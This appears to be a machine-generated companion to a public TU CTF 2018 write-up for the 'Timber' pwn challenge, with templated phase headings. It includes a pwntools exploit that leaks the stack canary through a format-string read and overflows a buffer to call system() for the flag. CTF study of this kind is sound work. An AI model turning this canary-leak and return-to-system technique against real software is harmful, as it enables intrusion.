# Timber

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7061E30A73696F0F`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2018/pwn/timber/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/timber/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tu CTF 2018
**Difficulty:** 

## Description

Public tu ctf 2018 write-up for Timber.

## Concept

Reproduce the documented solution for Timber and recover the flag.

## Objective

Reproduce the documented solution for Timber and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, pwntools, gdb, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
vagrant@amy:~/share/timber$ file timber
timber: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=5f25b2cc724fad9767439392ba05ac91177ae3ee, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** vagrant@amy:~/share/timber$ ./timber
Welcome to Timber™!
The world's largest lumberjack dating site
Please enter your name: jack
Alright jack
Let's find you a match!
Options:
 l: Swipe Left
 r: Swipe Right
 s: Super Swipe

Eastern Pine age 4183? l
American Elm age 502? r
American Beech age 796? s
+Match Found!
----------------- American Beech ----------------
[American Beech] So, are you a tree hugger or what.
hello
[American Beech] Pff, lumberjacks are all the same.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux')
# p = process('./timber')
p = remote('{target_ip} ', 12345)

flag_cmd = 0x8048ba0
system = 0x08048500

p.sendline('%17$x')
p.recvuntil('Alright ')
leak = p.recvuntil('\n').strip()
canary = int(leak, 16)

log.info('Canary: {}'.format(hex(canary)))

payload = ''
payload += 'a' * 48
payload += p32(canary)
payload += 'a' * 8
payload += p32(system)
payload += 'a' * 4
payload += p32(flag_cmd)

p.sendline('s')

p.sendline(payload)
p.recvuntil('same.\n')
flag = p.recvuntil('\n').strip()
log.success(flag)
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2018/pwn/timber/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/timber/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
